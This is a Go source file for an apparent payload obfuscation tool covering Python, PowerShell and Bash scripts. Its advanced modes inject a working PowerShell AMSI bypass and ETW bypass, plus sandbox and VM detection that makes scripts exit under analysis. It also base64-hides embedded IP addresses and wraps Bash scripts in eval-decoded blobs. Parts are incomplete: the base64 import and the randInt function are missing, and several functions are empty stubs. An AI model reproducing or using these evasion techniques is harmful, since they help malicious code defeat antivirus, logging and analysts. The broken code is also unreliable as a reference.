package obfuscator

import (
	"fmt"
	"regexp"
	"strings"
)

// LanguageObfuscator provides language-specific obfuscation
type LanguageObfuscator interface {
	Obfuscate(code string, level string) (string, error)
}

// PythonObfuscator obfuscates Python code
type PythonObfuscator struct {
	engine *Engine
}

// NewPythonObfuscator creates a new Python obfuscator
func NewPythonObfuscator(engine *Engine) *PythonObfuscator {
	return &PythonObfuscator{engine: engine}
}

// Obfuscate obfuscates Python code
func (o *PythonObfuscator) Obfuscate(code string, level string) (string, error) {
	switch level {
	case "basic":
		return o.basicObfuscation(code)
	case "medium":
		return o.mediumObfuscation(code)
	case "advanced":
		return o.advancedObfuscation(code)
	default:
		return code, nil
	}
}

func (o *PythonObfuscator) basicObfuscation(code string) (string, error) {
	// Remove comments
	code = regexp.MustCompile(`#.*$`).ReplaceAllString(code, "")

	// Encode strings
	code = o.encodeStrings(code)

	// Rename variables
	code = o.renameVariables(code)

	return code, nil
}

func (o *PythonObfuscator) mediumObfuscation(code string) (string, error) {
	code, _ = o.basicObfuscation(code)

	// Add dead code
	code = o.insertDeadCode(code)

	// Encrypt strings
	code = o.encryptStrings(code)

	return code, nil
}

func (o *PythonObfuscator) advancedObfuscation(code string) (string, error) {
	code, _ = o.mediumObfuscation(code)

	// Add sandbox evasion
	code = o.addSandboxCheck(code)

	// Compile to bytecode hint
	code = o.addBytecodeHint(code)

	return code, nil
}

func (o *PythonObfuscator) encodeStrings(code string) string {
	// Encode IP addresses and sensitive strings
	ipPattern := regexp.MustCompile(`"(\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3})"`)
	return ipPattern.ReplaceAllStringFunc(code, func(match string) string {
		ip := match[1 : len(match)-1]
		encoded := base64Encode([]byte(ip))
		return fmt.Sprintf(`__import__('base64').b64decode("%s").decode()`, encoded)
	})
}

func (o *PythonObfuscator) renameVariables(code string) string {
	// Simple variable renaming
	varPattern := regexp.MustCompile(`\b([a-zA-Z_][a-zA-Z0-9_]*)\s*=`)
	varMap := make(map[string]string)

	matches := varPattern.FindAllStringSubmatch(code, -1)
	for _, match := range matches {
		if len(match) > 1 {
			oldName := match[1]
			if _, exists := varMap[oldName]; !exists {
				varMap[oldName] = generateRandomName()
			}
		}
	}

	for oldName, newName := range varMap {
		re := regexp.MustCompile(`\b` + regexp.QuoteMeta(oldName) + `\b`)
		code = re.ReplaceAllString(code, newName)
	}

	return code
}

func (o *PythonObfuscator) insertDeadCode(code string) string {
	deadCode := `
if False:
    _ = 42
    __ = "debug"
`
	lines := strings.Split(code, "\n")
	if len(lines) > 3 {
		lines = append(lines[:3], append([]string{deadCode}, lines[3:]...)...)
		return strings.Join(lines, "\n")
	}
	return deadCode + code
}

func (o *PythonObfuscator) encryptStrings(code string) string {
	// Implement string encryption with runtime decryption
	return code
}

func (o *PythonObfuscator) addSandboxCheck(code string) string {
	sandboxCheck := `
import os
if os.cpu_count() < 2 or os.environ.get('USERNAME') in ['sandbox', 'vmware', 'virtualbox']:
    exit()
`
	return sandboxCheck + "\n" + code
}

func (o *PythonObfuscator) addBytecodeHint(code string) string {
	// Add hint for bytecode compilation
	return "# -*- coding: utf-8 -*-\n" + code
}

// PowerShellObfuscator obfuscates PowerShell code
type PowerShellObfuscator struct {
	engine *Engine
}

// NewPowerShellObfuscator creates a new PowerShell obfuscator
func NewPowerShellObfuscator(engine *Engine) *PowerShellObfuscator {
	return &PowerShellObfuscator{engine: engine}
}

// Obfuscate obfuscates PowerShell code
func (o *PowerShellObfuscator) Obfuscate(code string, level string) (string, error) {
	switch level {
	case "basic":
		return o.basicObfuscation(code)
	case "medium":
		return o.mediumObfuscation(code)
	case "advanced":
		return o.advancedObfuscation(code)
	default:
		return code, nil
	}
}

func (o *PowerShellObfuscator) basicObfuscation(code string) (string, error) {
	// Remove comments
	code = regexp.MustCompile(`#.*$`).ReplaceAllString(code, "")
	code = regexp.MustCompile(`<#.*?#>`).ReplaceAllString(code, "")

	// Variable name randomization
	code = o.randomizeVars(code)

	// String concatenation
	code = o.concatStrings(code)

	return code, nil
}

func (o *PowerShellObfuscator) mediumObfuscation(code string) (string, error) {
	code, _ = o.basicObfuscation(code)

	// Command encoding
	code = o.encodeCommands(code)

	// Backtick insertion
	code = o.insertBackticks(code)

	// Case randomization
	code = o.randomizeCase(code)

	return code, nil
}

func (o *PowerShellObfuscator) advancedObfuscation(code string) (string, error) {
	code, _ = o.mediumObfuscation(code)

	// Add AMSI bypass
	code = o.addAMSIBypass(code)

	// Add ETW bypass
	code = o.addETWBypass(code)

	// Compress and encode
	code = o.compressAndEncode(code)

	return code, nil
}

func (o *PowerShellObfuscator) randomizeVars(code string) string {
	varPattern := regexp.MustCompile(`\$([a-zA-Z_][a-zA-Z0-9_]*)`)
	varMap := make(map[string]string)

	matches := varPattern.FindAllStringSubmatch(code, -1)
	for _, match := range matches {
		if len(match) > 1 {
			oldName := match[1]
			if _, exists := varMap[oldName]; !exists {
				varMap[oldName] = generateRandomName()
			}
		}
	}

	for oldName, newName := range varMap {
		re := regexp.MustCompile(`\$` + regexp.QuoteMeta(oldName) + `\b`)
		code = re.ReplaceAllString(code, "$"+newName)
	}

	return code
}

func (o *PowerShellObfuscator) concatStrings(code string) string {
	// Break strings into concatenated parts
	stringPattern := regexp.MustCompile(`"([^"]*)"`)
	return stringPattern.ReplaceAllStringFunc(code, func(match string) string {
		content := match[1 : len(match)-1]
		if len(content) < 5 {
			return match
		}

		// Split into parts
		parts := []string{}
		for i := 0; i < len(content); i += 3 {
			end := i + 3
			if end > len(content) {
				end = len(content)
			}
			parts = append(parts, `"`+content[i:end]+`"`)
		}

		return strings.Join(parts, "+")
	})
}

func (o *PowerShellObfuscator) encodeCommands(code string) string {
	// Encode using [Convert]::ToBase64String
	return code
}

func (o *PowerShellObfuscator) insertBackticks(code string) string {
	// Insert backticks in variable names and commands
	return code
}

func (o *PowerShellObfuscator) randomizeCase(code string) string {
	// Randomize case of cmdlets
	cmdletPattern := regexp.MustCompile(`\b([A-Z][a-z]+-[A-Z][a-zA-Z]+)\b`)
	return cmdletPattern.ReplaceAllStringFunc(code, func(match string) string {
		result := ""
		for _, c := range match {
			if randInt(2) == 1 {
				result += strings.ToUpper(string(c))
			} else {
				result += strings.ToLower(string(c))
			}
		}
		return result
	})
}

func (o *PowerShellObfuscator) addAMSIBypass(code string) string {
	amsiBypass := `
$a=[Ref].Assembly.GetTypes()|Where-Object{$_.Name-like"*iUtils"};$b=$a.GetFields('NonPublic,Static')|Where-Object{$_.Name-like"*Context"};$b.SetValue($null,[IntPtr]::Zero);
`
	return amsiBypass + code
}

func (o *PowerShellObfuscator) addETWBypass(code string) string {
	etwBypass := `
$e=[Ref].Assembly.GetTypes()|Where-Object{$_.Name-like"*tProvider"};$f=$e.GetFields('NonPublic,Static')|Where-Object{$_.Name-like"*ble"};$f.SetValue($null,0);
`
	return etwBypass + code
}

func (o *PowerShellObfuscator) compressAndEncode(code string) string {
	// Compress and base64 encode the script
	return code
}

// BashObfuscator obfuscates Bash code
type BashObfuscator struct {
	engine *Engine
}

// NewBashObfuscator creates a new Bash obfuscator
func NewBashObfuscator(engine *Engine) *BashObfuscator {
	return &BashObfuscator{engine: engine}
}

// Obfuscate obfuscates Bash code
func (o *BashObfuscator) Obfuscate(code string, level string) (string, error) {
	switch level {
	case "basic":
		return o.basicObfuscation(code)
	case "medium":
		return o.mediumObfuscation(code)
	case "advanced":
		return o.advancedObfuscation(code)
	default:
		return code, nil
	}
}

func (o *BashObfuscator) basicObfuscation(code string) (string, error) {
	// Remove comments
	code = regexp.MustCompile(`#.*$`).ReplaceAllString(code, "")

	// Variable name randomization
	code = o.randomizeVars(code)

	// Command substitution variations
	code = o.varyCommandSubstitution(code)

	return code, nil
}

func (o *BashObfuscator) mediumObfuscation(code string) (string, error) {
	code, _ = o.basicObfuscation(code)

	// Hex encoding
	code = o.hexEncodeStrings(code)

	// Base64 encoding
	code = o.base64EncodeCommands(code)

	return code, nil
}

func (o *BashObfuscator) advancedObfuscation(code string) (string, error) {
	code, _ = o.mediumObfuscation(code)

	// Add sandbox detection
	code = o.addSandboxDetection(code)

	// Encode entire script
	code = o.encodeEntireScript(code)

	return code, nil
}

func (o *BashObfuscator) randomizeVars(code string) string {
	varPattern := regexp.MustCompile(`\b([a-zA-Z_][a-zA-Z0-9_]*)=`)
	varMap := make(map[string]string)

	matches := varPattern.FindAllStringSubmatch(code, -1)
	for _, match := range matches {
		if len(match) > 1 {
			oldName := match[1]
			if _, exists := varMap[oldName]; !exists {
				varMap[oldName] = generateRandomName()
			}
		}
	}

	for oldName, newName := range varMap {
		re := regexp.MustCompile(`\b` + regexp.QuoteMeta(oldName) + `\b`)
		code = re.ReplaceAllString(code, newName)
	}

	return code
}

func (o *BashObfuscator) varyCommandSubstitution(code string) string {
	// Change $(cmd) to `cmd` randomly
	return code
}

func (o *BashObfuscator) hexEncodeStrings(code string) string {
	// Encode strings as hex
	return code
}

func (o *BashObfuscator) base64EncodeCommands(code string) string {
	// Encode commands as base64
	return code
}

func (o *BashObfuscator) addSandboxDetection(code string) string {
	sandboxCheck := `
if [ $(cat /proc/cpuinfo | grep processor | wc -l) -lt 2 ] || [ -d /proc/vz ]; then exit; fi
`
	return sandboxCheck + code
}

func (o *BashObfuscator) encodeEntireScript(code string) string {
	// Encode the entire script and wrap in decoder
	encoded := base64Encode([]byte(code))
	return fmt.Sprintf(`eval $(echo "%s" | base64 -d)`, encoded)
}

// Language-specific obfuscation registry
var languageObfuscators = map[string]func(*Engine) LanguageObfuscator{
	"python":     func(e *Engine) LanguageObfuscator { return NewPythonObfuscator(e) },
	"powershell": func(e *Engine) LanguageObfuscator { return NewPowerShellObfuscator(e) },
	"bash":       func(e *Engine) LanguageObfuscator { return NewBashObfuscator(e) },
}

// GetLanguageObfuscator returns the appropriate obfuscator for a language
func GetLanguageObfuscator(language string, engine *Engine) LanguageObfuscator {
	if factory, exists := languageObfuscators[language]; exists {
		return factory(engine)
	}
	return nil
}

// Utility functions
func base64Encode(data []byte) string {
	return base64.StdEncoding.EncodeToString(data)
}

func generateRandomName() string {
	const charset = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ"
	length := 8
	b := make([]byte, length)
	for i := range b {
		b[i] = charset[randInt(len(charset))]
	}
	return string(b)
}
